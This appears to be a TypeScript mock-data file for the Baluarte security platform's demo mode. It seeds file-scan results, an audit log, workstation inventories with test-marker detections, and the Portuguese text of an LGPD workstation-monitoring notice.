    threat: 'Eicar-Signature',
    scannedAt: diasAntesDoRelogio(1),
    secondOpinion: {
      source: 'VirusTotal',
      status: 'malicious',
      reason: null,
      detections: 61,
      total: 68,
      checkedAt: daysAgo(1),
      link: vtLink('275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f'),
    },
  },
  {
    id: 'arq-002',
    userId: 'u-000',
    name: 'orcamento-2027.xlsx',
    size: 1_532_004,
    sha256: 'a25c22a11d33d444ecb9aa93185aa15bf2b1e1264137dffc40b7cab7922deae9',
    result: 'clean',
    threat: null,
    scannedAt: diasAntesDoRelogio(3),
    secondOpinion: {
      source: 'VirusTotal',
      status: 'unknown',
      reason: null,
      detections: null,
      total: null,
      checkedAt: daysAgo(3),
      link: vtLink('a25c22a11d33d444ecb9aa93185aa15bf2b1e1264137dffc40b7cab7922deae9'),
    },
  },
  {
    id: 'arq-001',
    userId: 'u-002',
    name: 'nota-fiscal-setembro.zip',
    size: 88_412,
    sha256: '3549553e9afd4ef7fd5a5e81e7f5220a595a6132c1058e877db55fa473e3e5cf',
    result: 'clean',
    threat: null,
    scannedAt: diasAntesDoRelogio(6),
    // Análise anterior à segunda opinião (B20).
    secondOpinion: null,
  },
  // B23: anexo da campanha de junho enviado pelo colaborador para análise. Sem ameaça conhecida
  // (a detecção por regra própria se demonstra ao vivo, com o marcador de teste do Baluarte).
  {
    id: 'arq-000',
    userId: 'u-002',
    campaignEventId: COLLAB_RECIPIENT_ID,
    name: 'fatura-junho.pdf',
    size: 48_211,
    sha256: '9c1f0e3a7b5d2c4e6f8a0b1c3d5e7f9a2b4c6d8e0f1a3b5c7d9e1f2a4b6c8d0e',
    result: 'clean',
    threat: null,
    scannedAt: diasAntesDoRelogio(90),
    secondOpinion: {
      source: 'VirusTotal',
      status: 'unknown',
      reason: null,
      detections: null,
      total: null,
      checkedAt: daysAgo(90),
      link: vtLink('9c1f0e3a7b5d2c4e6f8a0b1c3d5e7f9a2b4c6d8e0f1a3b5c7d9e1f2a4b6c8d0e'),
    },
  },
];

// -----------------------------------------------------------------------------
// Auditoria (RN-008) — trilha de exemplo, mais recente primeiro. As ações são os mesmos
// códigos que o servidor grava; `user: null` = conta excluída ou ação sem autor.
// -----------------------------------------------------------------------------

const ADMIN_REF = { id: 'u-000', name: 'Leonardo Rodrigues', email: 'admin@empresa.com' };
const ANALYST_REF = { id: 'u-001', name: 'Rafael Nunes', email: 'analista@empresa.com' };
const COLLAB_REF = { id: 'u-002', name: 'João Pereira', email: 'colaborador@empresa.com' };
const EDSON_REF = { id: 'u-003', name: 'Edson Marcelino', email: 'edson.marcelino@empresa.com' };

const AUDIT_ENTRIES: AuditEntry[] = [
  { id: 'aud-030', action: 'LOGIN', detail: null, at: hoursAgo(3), user: ADMIN_REF, origin: 'user' },
  {
    id: 'aud-029',
    action: 'ALTERAR_STATUS_VULNERABILIDADE',
    detail: 'vuln-002 (portal.empresa.com, A03:2021): Aberta → Em remediação',
    at: hoursAgo(5),
    user: ANALYST_REF,
    origin: 'user',
  },
  {
    id: 'aud-028',
    action: 'INICIAR_VARREDURA',
    detail: 'scan-014 no ativo asset-003 (portal.empresa.com)',
    at: hoursAgo(8),
    user: ANALYST_REF,
    origin: 'user',
  },
  { id: 'aud-027', action: 'LOGIN', detail: null, at: hoursAgo(9), user: ANALYST_REF, origin: 'user' },
  {
    id: 'aud-026',
    action: 'REPORTAR_PHISHING',
    detail: 'Simulação Q3 – Financeiro / colaborador@empresa.com',
    at: hoursAgo(20),
    user: COLLAB_REF,
    origin: 'user',
  },
  {
    id: 'aud-025',
    action: 'CONCLUIR_TREINAMENTO',
    detail: 'Simulação Q3 – Financeiro / ana.souza@empresa.com',
    at: daysAgo(1),
    user: { id: 'u-004', name: 'Ana Souza', email: 'ana.souza@empresa.com' },
    origin: 'user',
  },
  {
    id: 'aud-024',
    action: 'CLIQUE_LINK_PHISHING',
    detail: 'Simulação Q3 – Financeiro / ana.souza@empresa.com',
    at: daysAgo(1.05),
    user: { id: 'u-004', name: 'Ana Souza', email: 'ana.souza@empresa.com' },
    origin: 'user',
  },
  {
    id: 'aud-023',
    action: 'ENVIAR_CAMPANHA',
    detail: 'camp-001: 24 de 24 e-mail(s) enviado(s)',
    at: daysAgo(2),
    user: ANALYST_REF,
    origin: 'user',
  },
  {
    id: 'aud-022',
    action: 'CRIAR_CAMPANHA',
    detail: 'camp-001 (Simulação Q3 – Financeiro, urgencia, 24 destinatário(s))',
    at: daysAgo(2.01),
    user: ANALYST_REF,
    origin: 'user',
  },
  {
    id: 'aud-021',
    action: 'LOGIN_BLOQUEADO',
    detail: '5 falhas em 15 min',
    at: daysAgo(2.5),
    user: COLLAB_REF,
    origin: 'user',
  },
  {
    id: 'aud-020',
    action: 'ALTERAR_STATUS_VULNERABILIDADE',
    detail: 'vuln-013 (db.empresa.com, A06:2021): Em remediação → Resolvida',
    at: daysAgo(3),
    user: ANALYST_REF,
    origin: 'user',
  },
  {
    id: 'aud-019',
    action: 'ATUALIZAR_USUARIO',
    detail: 'u-005: perfil, departamento',
    at: daysAgo(4),
    user: ADMIN_REF,
    origin: 'user',
  },
  {
    id: 'aud-018',
    action: 'ENVIAR_RESET_SENHA',
    detail: 'bruno.lima@empresa.com',
    at: daysAgo(4.2),
    user: ADMIN_REF,
    origin: 'user',
  },
  {
    id: 'aud-017',
    action: 'INICIAR_VARREDURA',
    detail: 'scan-012 no ativo asset-005 (db.empresa.com)',
    at: daysAgo(5),
    user: EDSON_REF,
    origin: 'user',
  },
  {
    id: 'aud-016',
    action: 'CRIAR_ATIVO',
    detail: 'asset-006 (192.168.0.20, Servidor)',
    at: daysAgo(6),
    user: EDSON_REF,
    origin: 'user',
  },
  { id: 'aud-015', action: 'LOGOUT', detail: null, at: daysAgo(6.5), user: EDSON_REF, origin: 'user' },
  {
    id: 'aud-014',
    action: 'ACEITAR_CONVITE',
    detail: null,
    at: daysAgo(8),
    user: { id: 'u-007', name: 'Marina Costa', email: 'marina.costa@empresa.com' },
    origin: 'user',
  },
  {
    id: 'aud-013',
    action: 'ENVIAR_CONVITE',
    detail: 'marina.costa@empresa.com',
    at: daysAgo(9),
    user: ADMIN_REF,
    origin: 'user',
  },
  {
    id: 'aud-012',
    action: 'CRIAR_USUARIO',
    detail: 'u-007 (marina.costa@empresa.com, Colaborador)',
    at: daysAgo(9.01),
    user: ADMIN_REF,
    origin: 'user',
  },
  {
    id: 'aud-011',
    action: 'CRIAR_DEPARTAMENTO',
    detail: 'Jurídico',
    at: daysAgo(10),
    user: ADMIN_REF,
    origin: 'user',
  },
  {
    id: 'aud-010',
    action: 'EXCLUIR_USUARIO',
    detail: 'u-099 (estagiario@empresa.com)',
    at: daysAgo(12),
    user: ADMIN_REF,
    origin: 'user',
  },
  {
    id: 'aud-009',
    action: 'CLIQUE_LINK_PHISHING',
    detail: 'Campanha Junho 2026 – Urgência / ex.colaborador@empresa.com',
    at: daysAgo(14),
    user: null,
    origin: 'removed',
  },
  { id: 'aud-008', action: 'ALTERAR_SENHA', detail: null, at: daysAgo(15), user: COLLAB_REF, origin: 'user' },
  {
    id: 'aud-007',
    action: 'SOLICITAR_RESET_SENHA',
    detail: null,
    at: daysAgo(15.1),
    user: COLLAB_REF,
    origin: 'user',
  },
  {
    id: 'aud-006',
    action: 'REDEFINIR_SENHA',
    detail: null,
    at: daysAgo(15.05),
    user: COLLAB_REF,
    origin: 'user',
  },
  {
    id: 'aud-005',
    action: 'EXCLUIR_CAMPANHA',
    detail: 'camp-090 (Rascunho antigo)',
    at: daysAgo(20),
    user: ANALYST_REF,
    origin: 'user',
  },
  {
    id: 'aud-004',
    action: 'EXCLUIR_DEPARTAMENTO',
    detail: 'Temporário',
    at: daysAgo(25),
    user: ADMIN_REF,
    origin: 'user',
  },
  {
    id: 'aud-003',
    action: 'CRIAR_ATIVO',
    detail: 'asset-005 (db.empresa.com, Banco de Dados)',
    at: daysAgo(30),
    user: ANALYST_REF,
    origin: 'user',
  },
  {
    id: 'aud-002',
    action: 'CRIAR_ATIVO',
    detail: 'asset-003 (portal.empresa.com, Aplicacao)',
    at: daysAgo(31),
    user: ANALYST_REF,
    origin: 'user',
  },
  { id: 'aud-001', action: 'LOGIN', detail: null, at: daysAgo(31.1), user: ANALYST_REF, origin: 'user' },
];

export const MOCK_AUDIT_LOG: AuditEntry[] = [...AUDIT_ENTRIES].sort(
  (a, b) => Date.parse(b.at) - Date.parse(a.at),
);

// ---- Estações monitoradas (B13) ---------------------------------------------

/**
 * Janela do mock até a estação virar offline: a mesma do servidor fora de produção
 * (3 intervalos de coleta de 5 min; ver `CICLOS_ATE_OFFLINE` no backend).
 */
export const MOCK_STATION_OFFLINE_AFTER_SEC = 900;

/** Estação guardada no mock: o status e os totais são calculados na leitura, como no servidor. */
export type MockStation = Omit<
  StationDetail,
  | 'status'
  | 'softwareCount'
  | 'portCount'
  | 'offlineAfterSec'
  | 'verifiedAt'
  | 'findingsTotal'
  | 'findingsOpen'
  | 'threats'
  | 'threatsTotal'
  | 'activeThreats'
> & {
  /** B14: estado do cruzamento com as bases de vulnerabilidades (a verificação preenche). */
  verifiedAt?: string | null;
  findingsTotal?: number;
  findingsOpen?: number;
  /** W02: arquivos maliciosos que o agente achou nas pastas de risco. */
  threats?: StationThreat[];
};

/**
 * Quantos CVEs com nota a verificação simulada (B14) encontra em cada estação. A ops-ws-05 é
 * RHEL, sem cobertura no OSV; a COM-NB-01 ainda não mandou inventário.
 */
export const MOCK_STATION_CVES: Record<string, number> = { 'ws-001': 3, 'ws-002': 2, 'ws-003': 4 };

function sw(
  name: string,
  version: string,
  vendor: string | null,
  source: StationSoftware['source'],
): StationSoftware {
  return { name, version, vendor, source };
}

function tcp(port: number, address: string, process: string | null): StationPort {
  return { port, protocol: 'TCP', address, process };
}

function udp(port: number, address: string, process: string | null): StationPort {
  return { port, protocol: 'UDP', address, process };
}

/**
 * Estações iniciais, com o último contato relativo a `nowMs` (o relógio real, para que o
 * online/offline faça sentido na demonstração): Windows e Linux, uma parada há dias
 * (offline) e uma recém-inscrita, ainda sem inventário. Os ativos delas não entram em
 * MOCK_ASSETS: as telas de ativos e varreduras do mock seguem só com os ativos de rede.
 */
export function buildMockStations(nowMs: number = Date.now()): MockStation[] {
  const ago = (ms: number) => new Date(nowMs - ms).toISOString();
  const hostId = (n: number) => `4c4c4544-0042-3510-8052-b4c04f4d3${String(n).padStart(3, '0')}`;
  return [
    {
      id: 'ws-001',
      assetId: 'asset-ws-001',
      name: 'FIN-NB-07',
      host: 'fin-nb-07.empresa.local',
      identifier: hostId(1),
      os: 'Microsoft Windows 11 Pro 10.0.22631',
      osPlatform: 'windows',
      osBuild: '22631',
      lastSeenAt: ago(2 * MINUTE_MS),
      enrolledAt: ago(21 * DAY_MS),
      inventoryAt: ago(4 * MINUTE_MS),
      software: [
        sw('7-Zip 23.01 (x64)', '23.01', 'Igor Pavlov', 'programs'),
        sw('Adobe Acrobat Reader (64-bit)', '24.003.20112', 'Adobe', 'programs'),
        sw('Google Chrome', '129.0.6668.90', 'Google LLC', 'programs'),
        sw(
          'Microsoft 365 Apps for business - pt-br',
          '16.0.17928.20156',
          'Microsoft Corporation',
          'programs',
        ),
        sw('Microsoft Edge', '129.0.2792.79', 'Microsoft Corporation', 'programs'),
        sw('osquery', '5.12.1', 'osquery', 'programs'),
        sw('Zoom Workplace (64-bit)', '6.2.3', 'Zoom Video Communications, Inc.', 'programs'),
      ],
      ports: [
        tcp(135, '0.0.0.0', 'svchost.exe'),
        udp(137, '192.168.10.47', 'System'),
        tcp(445, '0.0.0.0', 'System'),
        tcp(3389, '0.0.0.0', 'svchost.exe'),
        tcp(5040, '0.0.0.0', 'svchost.exe'),
      ],
      threats: [
        {
          // O marcador de teste inofensivo do Baluarte (BaluarteMarcadorTeste), como na
          // demonstração do antivírus: nada malicioso de verdade.
          id: 'thr-001',
          detection: 'yara',
          path: 'C:\\Users\\ana.souza\\Downloads\\nota-fiscal-outubro.txt',
          sha256: '3f5c0b2d8e9a4c1f7b6e5d4c3b2a1908f7e6d5c4b3a291807f6e5d4c3b2a1908',
          rules: 'BaluarteMarcadorTeste',
          detectedAt: ago(5 * HOUR_MS),
          lastSeenAt: ago(25 * MINUTE_MS),
          removedAt: null,
          active: true,
        },
        {
          id: 'thr-002',
          detection: 'hash',
          path: 'C:\\Users\\ana.souza\\AppData\\Local\\Temp\\fatura.html',
          sha256: '9a8b7c6d5e4f30211f2e3d4c5b6a79880f1e2d3c4b5a69788796a5b4c3d2e1f0',
          rules: 'SHA256_CONHECIDO',
          detectedAt: ago(3 * DAY_MS),
          lastSeenAt: ago(2 * DAY_MS),
          removedAt: ago(2 * DAY_MS - 2 * HOUR_MS),
          active: false,
        },
      ],
    },
    {
      id: 'ws-002',
      assetId: 'asset-ws-002',
      name: 'dev-ws-02',
      host: 'dev-ws-02.empresa.local',
      identifier: hostId(2),
      os: 'Ubuntu 22.04.4 LTS (Jammy Jellyfish)',
      osPlatform: 'ubuntu',
      osBuild: null,
      lastSeenAt: ago(1 * MINUTE_MS),
      enrolledAt: ago(34 * DAY_MS),
      inventoryAt: ago(3 * MINUTE_MS),
      software: [
        sw('curl', '7.81.0-1ubuntu1.18', 'Ubuntu Developers', 'deb_packages'),
        sw('docker-ce', '5:27.3.1-1~ubuntu.22.04~jammy', 'Docker', 'deb_packages'),
        sw('git', '1:2.34.1-1ubuntu1.11', 'Ubuntu Developers', 'deb_packages'),
        sw('openssh-server', '1:8.9p1-3ubuntu0.10', 'Ubuntu Developers', 'deb_packages'),
        sw('openssl', '3.0.2-0ubuntu1.18', 'Ubuntu Developers', 'deb_packages'),
        sw('osquery', '5.12.1-1.linux', 'osquery', 'deb_packages'),
        sw('postgresql-16', '16.4-1.pgdg22.04+2', 'Debian PostgreSQL Maintainers', 'deb_packages'),
        sw('python3', '3.10.6-1~22.04.1', 'Ubuntu Developers', 'deb_packages'),
      ],
      ports: [
        tcp(22, '0.0.0.0', 'sshd'),
        udp(68, '0.0.0.0', 'dhclient'),
        tcp(5432, '127.0.0.1', 'postgres'),
        tcp(8080, '0.0.0.0', 'node'),
      ],
    },
    {
      id: 'ws-003',
      assetId: 'asset-ws-003',
      name: 'RH-NB-03',
      host: 'rh-nb-03.empresa.local',
      identifier: hostId(3),
      os: 'Microsoft Windows 10 Pro 10.0.19045',
      osPlatform: 'windows',
      osBuild: '19045',
      lastSeenAt: ago(2 * DAY_MS + 5 * HOUR_MS),
      enrolledAt: ago(48 * DAY_MS),
      inventoryAt: ago(2 * DAY_MS + 5 * HOUR_MS),
      software: [
        sw('Google Chrome', '118.0.5993.118', 'Google LLC', 'programs'),
        sw('Java 8 Update 381', '8.0.3810.9', 'Oracle Corporation', 'programs'),
        sw('Microsoft Office Profissional Plus 2016', '16.0.4266.1001', 'Microsoft Corporation', 'programs'),
        sw('osquery', '5.12.1', 'osquery', 'programs'),
        sw('WinRAR 6.02 (64-bit)', '6.02.0', 'win.rar GmbH', 'programs'),
      ],
      ports: [tcp(135, '0.0.0.0', 'svchost.exe'), tcp(445, '0.0.0.0', 'System')],
    },
    {
      id: 'ws-004',
      assetId: 'asset-ws-004',
      name: 'ops-ws-05',
      host: 'ops-ws-05.empresa.local',
      identifier: hostId(4),
      os: 'Red Hat Enterprise Linux 9.4 (Plow)',
      osPlatform: 'rhel',
      osBuild: null,
      lastSeenAt: ago(6 * MINUTE_MS),
      enrolledAt: ago(12 * DAY_MS),
      inventoryAt: ago(6 * MINUTE_MS),
      software: [
        sw('bash', '5.1.8-9.el9', 'Red Hat, Inc.', 'rpm_packages'),
        sw('openssh-server', '8.7p1-38.el9', 'Red Hat, Inc.', 'rpm_packages'),
        sw('openssl', '3.0.7-27.el9', 'Red Hat, Inc.', 'rpm_packages'),
        sw('osquery', '5.12.1-1.linux', 'osquery', 'rpm_packages'),
      ],
      ports: [tcp(22, '0.0.0.0', 'sshd'), udp(323, '127.0.0.1', 'chronyd')],
    },
    {
      id: 'ws-005',
      assetId: 'asset-ws-005',
      name: 'COM-NB-01',
      host: 'com-nb-01.empresa.local',
      identifier: hostId(5),
      os: 'Microsoft Windows 11 Pro 10.0.26100',
      osPlatform: 'windows',
      osBuild: '26100',
      lastSeenAt: ago(30_000),
      enrolledAt: ago(30_000),
      inventoryAt: null,
      software: [],
      ports: [],
    },
  ];
}

// ---- Aviso de monitoramento da estação (B18) ---------------------------------
// CÓPIA do texto que a API serve (backend/src/models/avisoMonitoramento.model.ts, o lugar
// único do texto, com a frequência de coleta calculada da configuração do agente), só para a
// demonstração em modo mock. O teste backend/tests/aviso-monitoramento.test.ts compara esta
// cópia com o texto servido pela API: mudou lá, muda aqui.
export const MOCK_MONITORING_NOTICE: Omit<MonitoringNotice, 'acknowledged' | 'acknowledgedAt'> = {
  version: '2026-12-05',
  draft: false,
  title: 'Aviso de Monitoramento das Estações de Trabalho e Tratamento de Dados',
  intro:
    'Este aviso descreve o monitoramento técnico das estações de trabalho pela plataforma Baluarte e o tratamento dos dados coletados. O reconhecimento deste aviso é condição para a utilização da plataforma: enquanto a ciência não for registrada, o acesso aos recursos do sistema permanece bloqueado.',
  sections: [
    {
      id: 'sobre',
      title: '1. Sobre o monitoramento',
      paragraphs: [
        'O Baluarte é uma plataforma de cibersegurança utilizada para identificar vulnerabilidades, acompanhar riscos tecnológicos e contribuir para a proteção dos sistemas e das informações da organização.',
        'Para auxiliar nessa proteção, a empresa poderá utilizar um agente de monitoramento técnico denominado osquery, instalado nas estações de trabalho corporativas. Esse agente realiza verificações periódicas e encaminha ao Baluarte informações técnicas sobre os equipamentos monitorados.',
        'O monitoramento tem finalidade preventiva e busca identificar programas desatualizados, possíveis falhas de segurança, serviços de rede expostos, arquivos maliciosos em pastas de risco e outras condições que possam representar riscos ao ambiente tecnológico da organização.',
        'Este aviso apresenta, de maneira clara e transparente, quais informações são coletadas, como são utilizadas, quem poderá acessá-las e quais são os direitos dos colaboradores em relação ao tratamento de seus dados.',
      ],
      items: [],
      notes: [],
    },
    {
      id: 'coletado',
      title: '2. Quais informações são coletadas?',
      paragraphs: [
        'O agente realiza coletas técnicas periódicas, limitadas às informações necessárias para a identificação e o acompanhamento de riscos de segurança.',
        'As informações coletadas incluem:',
      ],
      items: [
        'Programas instalados: nome, versão e a identificação de origem de cada software — o fornecedor, o mantenedor do pacote ou o identificador do aplicativo, conforme o sistema operacional do equipamento. Em sistemas baseados em Debian, também é coletado o pacote de origem (nome e, quando diferente, versão). A coleta ocorre a cada 1 hora.',
        'Sistema operacional: nome, versão, número de compilação (build) e plataforma do sistema operacional utilizado. A verificação ocorre a cada 6 horas.',
        'Portas de rede: as portas abertas, o protocolo e o endereço de escuta, e o nome do processo associado a cada uma — apenas o nome do processo, sem o caminho do arquivo nem a linha de comando —, permitindo identificar serviços potencialmente expostos. A verificação ocorre a cada 15 minutos.',
        'Arquivos maliciosos em pastas de risco: o agente verifica, na própria estação de trabalho, os arquivos das pastas de downloads e de arquivos temporários, incluindo as subpastas — nunca o disco inteiro —, comparando-os com as regras de detecção do Baluarte (regras YARA) e com a lista de impressões digitais (SHA-256) de arquivos já identificados como maliciosos pelo Baluarte ou pela equipe de segurança. Arquivos maiores que 50 MB não são verificados. O conteúdo dos arquivos não é enviado ao Baluarte: somente quando há detecção são transmitidos o caminho do arquivo, que pode conter o nome da pasta do usuário, a sua impressão digital (SHA-256) e o nome da regra que o identificou. A verificação ocorre a cada 2 horas.',
        'Identificação do equipamento: nome da estação de trabalho e identificador técnico utilizado para distinguir o dispositivo dentro da plataforma.',
        'Informações de comunicação: data e horário do último contato realizado entre o agente e o Baluarte, utilizados para acompanhar a conectividade do equipamento.',
      ],
      notes: [
        'Esses dados compõem um inventário técnico de segurança e permitem que a equipe responsável identifique situações que possam exigir atualização, correção ou investigação.',
        'As frequências indicadas são as aplicadas no ambiente de produção e podem variar ligeiramente (em até cerca de 10%) por motivos técnicos de distribuição da coleta.',
      ],
    },
    {
      id: 'nao-coletado',
      title: '3. Quais informações NÃO são coletadas?',
      paragraphs: [
        'O monitoramento descrito neste aviso não tem como objetivo acompanhar atividades pessoais, avaliar produtividade ou fiscalizar o comportamento individual dos colaboradores.',
        'O agente, na configuração prevista para o Baluarte, não realiza a leitura, captura ou transmissão de:',
      ],
      items: [
        'Arquivos pessoais ou documentos armazenados no computador, fora da verificação de arquivos maliciosos descrita na seção 2, que ocorre na própria estação e não transmite o conteúdo dos arquivos;',
        'Conteúdo de e-mails ou mensagens particulares;',
        'Histórico de navegação na internet;',
        'Senhas ou informações digitadas no teclado;',
        'Capturas de tela, imagens ou gravações da atividade do usuário;',
        'Dados de localização geográfica do colaborador.',
      ],
      notes: [
        'O módulo de análise de arquivos disponível no portal Baluarte funciona de maneira independente. Nesse recurso, a análise ocorre somente quando o próprio usuário seleciona e envia um arquivo à plataforma.',
        'O monitoramento técnico também não autoriza, por si só, o acesso ao conteúdo de informações particulares eventualmente armazenadas no equipamento.',
      ],
    },
    {
      id: 'finalidade',
      title: '4. Para quais finalidades os dados são utilizados?',
      paragraphs: [
        'As informações coletadas são utilizadas exclusivamente para finalidades relacionadas à segurança da informação e à proteção do ambiente tecnológico da organização.',
        'Entre essas finalidades estão a identificação de softwares com vulnerabilidades conhecidas, a detecção de serviços de rede potencialmente expostos, a detecção de arquivos maliciosos nas pastas de risco das estações, o acompanhamento das condições de segurança dos equipamentos e o apoio à definição de medidas preventivas e corretivas.',
        'O Baluarte permite relacionar as informações do inventário técnico a referências públicas de vulnerabilidades, auxiliando a equipe de segurança na identificação de riscos e na priorização das correções necessárias.',
        'As informações coletadas não se destinam à avaliação de desempenho profissional, ao controle de produtividade ou à análise de atividades pessoais dos colaboradores.',
      ],
      items: [],
      notes: [],
    },
    {
      id: 'acesso',
      title: '5. Quem pode acessar as informações?',
      paragraphs: [
        'O acesso ao inventário técnico das estações de trabalho é restrito aos usuários autorizados, conforme os perfis de acesso definidos na plataforma Baluarte.',
        'O Administrador possui acesso às informações de monitoramento e aos recursos necessários à administração da plataforma.',
        'O Analista pode consultar os inventários, acompanhar vulnerabilidades e executar as atividades de análise de segurança previstas para seu perfil.',
        'O Colaborador não possui permissão para consultar os inventários técnicos das estações de trabalho.',
        'Os alertas automáticos sobre arquivos maliciosos detectados nas estações são destinados somente a Administradores e Analistas e informam apenas o nome da estação e a regra de detecção, sem o caminho do arquivo.',
        'Essas restrições são aplicadas por mecanismos de controle de acesso baseados em funções (RBAC), com o objetivo de impedir o acesso a recursos incompatíveis com as permissões atribuídas a cada usuário.',
        'O tratamento das informações deve observar os princípios da necessidade, finalidade, segurança e prevenção previstos na legislação de proteção de dados pessoais.',
      ],
      items: [],
      notes: [],
    },
    {
      id: 'retencao',
      title: '6. Armazenamento e conservação das informações',
      paragraphs: [
        'O Baluarte mantém o inventário técnico mais recente de cada estação monitorada. A cada nova coleta, as informações correspondentes são atualizadas, substituindo os dados anteriores do inventário.',
        'As vulnerabilidades identificadas a partir dessas informações geram registros de segurança, denominados achados, que são conservados para acompanhamento e histórico. Quando tratados, os achados passam a constar como resolvidos ou como risco aceito; eles não são excluídos automaticamente pela plataforma.',
        'Os arquivos maliciosos detectados nas estações também geram registros de segurança, com o caminho do arquivo, a sua impressão digital (SHA-256) e a regra de detecção. Quando um arquivo deixa de aparecer nas verificações, o registro é mantido e passa a constar como não encontrado na última coleta.',
        'Cada detecção, e cada arquivo que deixa de ser encontrado, também é anotado na trilha de auditoria da plataforma, com o caminho do arquivo, a sua impressão digital (SHA-256) e a regra de detecção. A trilha de auditoria é acessível somente ao Administrador, e seus registros são conservados por no mínimo 12 meses.',
        'Os registros de ciência deste aviso são tratados separadamente do inventário técnico, para permitir a comprovação de que o colaborador recebeu as informações relativas ao monitoramento.',
        'Os dados deverão ser conservados somente pelo período necessário às finalidades informadas e às obrigações legais aplicáveis, observados os critérios de retenção da organização.',
      ],
      items: [],
      notes: [],
    },
    {
      id: 'base-legal',
      title: '7. Proteção dos dados e conformidade com a LGPD',
      paragraphs: [
        'O tratamento de dados pessoais relacionado ao monitoramento das estações de trabalho deverá observar a Lei nº 13.709/2018, conhecida como Lei Geral de Proteção de Dados Pessoais (LGPD).',
        'Quando devidamente demonstrados os requisitos legais, esse tratamento poderá fundamentar-se no legítimo interesse da organização em proteger seus sistemas, equipamentos, informações e infraestrutura tecnológica, conforme o artigo 7º, inciso IX, e o artigo 10 da LGPD.',
        'A utilização dessa hipótese legal pressupõe a avaliação da necessidade e da proporcionalidade do tratamento, considerando também os direitos, as liberdades fundamentais e as legítimas expectativas dos titulares dos dados.',
        'A organização deverá adotar medidas técnicas e administrativas adequadas à proteção das informações tratadas, em conformidade com o artigo 46 da LGPD.',
      ],
      items: [],
      notes: [],
    },
    {
      id: 'direitos',
      title: '8. Direitos dos colaboradores',
      paragraphs: [
        'Os colaboradores possuem os direitos previstos na LGPD, observados os requisitos e as condições estabelecidos na legislação.',
        'Entre esses direitos estão solicitar informações sobre o tratamento de seus dados pessoais, requerer a correção de dados incompletos ou inexatos, obter esclarecimentos sobre as finalidades do tratamento e apresentar oposição quando cabível.',
        'Dúvidas, solicitações ou questionamentos relacionados ao monitoramento poderão ser encaminhados à equipe responsável pela segurança da informação ou ao encarregado pelo tratamento de dados pessoais da organização, por meio dos canais oficiais disponibilizados pela empresa.',
      ],
      items: [],
      notes: [],
    },
    {
      id: 'ciencia',
      title: '9. Registro de ciência',
      paragraphs: [
        'Ao selecionar a opção "Li e estou ciente", o colaborador declara ter recebido e tomado conhecimento das informações apresentadas neste aviso, incluindo as finalidades do monitoramento, os tipos de dados coletados, a frequência das verificações e as condições de utilização das informações.',
        'O reconhecimento deste aviso é condição para a utilização da plataforma Baluarte: enquanto a ciência não for registrada, o acesso aos recursos do sistema permanece bloqueado. Esse bloqueio tem por objetivo assegurar que o colaborador tenha tomado conhecimento do monitoramento antes de utilizar a plataforma e não constitui pedido de consentimento para o tratamento de dados pessoais.',
        'O registro de ciência não constitui solicitação de consentimento para o tratamento de dados pessoais, nem representa renúncia aos direitos assegurados pela LGPD. Sua finalidade é documentar que as informações relativas ao monitoramento foram disponibilizadas ao colaborador.',
        'Para fins de rastreabilidade e transparência, o Baluarte registra a identificação do usuário que confirmou a ciência, a data e o horário da confirmação e a versão do aviso apresentada naquele momento.',
        'Caso este aviso seja atualizado, uma nova confirmação de ciência será solicitada para assegurar que os colaboradores tomem conhecimento das alterações realizadas.',
        'O registro de ciência não substitui as responsabilidades legais da organização quanto à proteção dos dados pessoais e à utilização adequada das informações coletadas.',
      ],
      items: [],
      notes: [],
    },
  ],
};

/** Ciências já registradas no seed do mock (do texto aprovado, 2026-10-10): o administrador e um analista. */
export interface MockMonitoringAcknowledgement {
  id: string;
  userId: string;
  version: string;
  acknowledgedAt: string;
}

export const MOCK_MONITORING_ACKS: MockMonitoringAcknowledgement[] = [
  // u-000 (Administrador) já leu a versão em vigor; u-003 ficou numa anterior de propósito, que
  // é a situação medida em produção em 19/10/2026: ciência antiga NÃO vale para o gate.
  { id: 'ack-001', userId: 'u-000', version: '2026-12-05', acknowledgedAt: '2026-12-05T12:10:00.000Z' },
  { id: 'ack-002', userId: 'u-003', version: '2026-10-10', acknowledgedAt: '2026-10-10T13:42:00.000Z' },
];
